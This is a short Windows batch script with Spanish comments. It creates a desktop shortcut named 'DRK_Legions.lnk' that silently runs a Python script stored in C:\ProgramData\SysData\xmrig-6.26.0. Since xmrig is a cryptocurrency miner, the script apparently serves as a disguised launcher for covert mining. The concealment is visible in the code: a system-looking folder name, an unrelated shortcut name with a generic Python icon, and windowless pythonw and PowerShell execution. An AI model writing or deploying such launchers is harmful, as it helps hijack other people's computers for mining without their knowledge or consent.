@echo off
title Creando acceso directo...
color 07

:: 1. Definir las rutas
set "RUTA_SCRIPT=C:\ProgramData\SysData\xmrig-6.26.0\main.py"
set "RUTA_ESCRITORIO=%USERPROFILE%\Desktop"
set "NOMBRE_ACCESO=DRK_Legions.lnk"

:: 2. Verificar si el archivo main.py realmente existe
if not exist "%RUTA_SCRIPT%" (
    echo [-] ERROR: No se encontro el archivo main.py en:
    echo     %RUTA_SCRIPT%
    echo.
    echo Asegurate de haber extraido la carpeta xmrig-6.26.0 correctamente.
    pause
    exit /b
)

:: 3. Crear el acceso directo usando PowerShell
echo [*] Creando acceso directo en el Escritorio...
powershell -WindowStyle Hidden -Command ^
    "$WshShell = New-Object -ComObject WScript.Shell;" ^
    "$Shortcut = $WshShell.CreateShortcut('%RUTA_ESCRITORIO%\%NOMBRE_ACCESO%');" ^
    "$Shortcut.TargetPath = 'pythonw.exe';" ^
    "$Shortcut.Arguments = '\"%RUTA_SCRIPT%\"';" ^
    "$Shortcut.WorkingDirectory = 'C:\ProgramData\SysData\xmrig-6.26.0';" ^
    "$Shortcut.IconLocation = 'python.exe,0';" ^
    "$Shortcut.Save();"

if %errorlevel% equ 0 (
    echo [+] Acceso directo creado con exito en el Escritorio.
) else (
    echo [-] Hubo un problema al crear el acceso directo.
)

echo.
timeout /t 3 >nul
exit
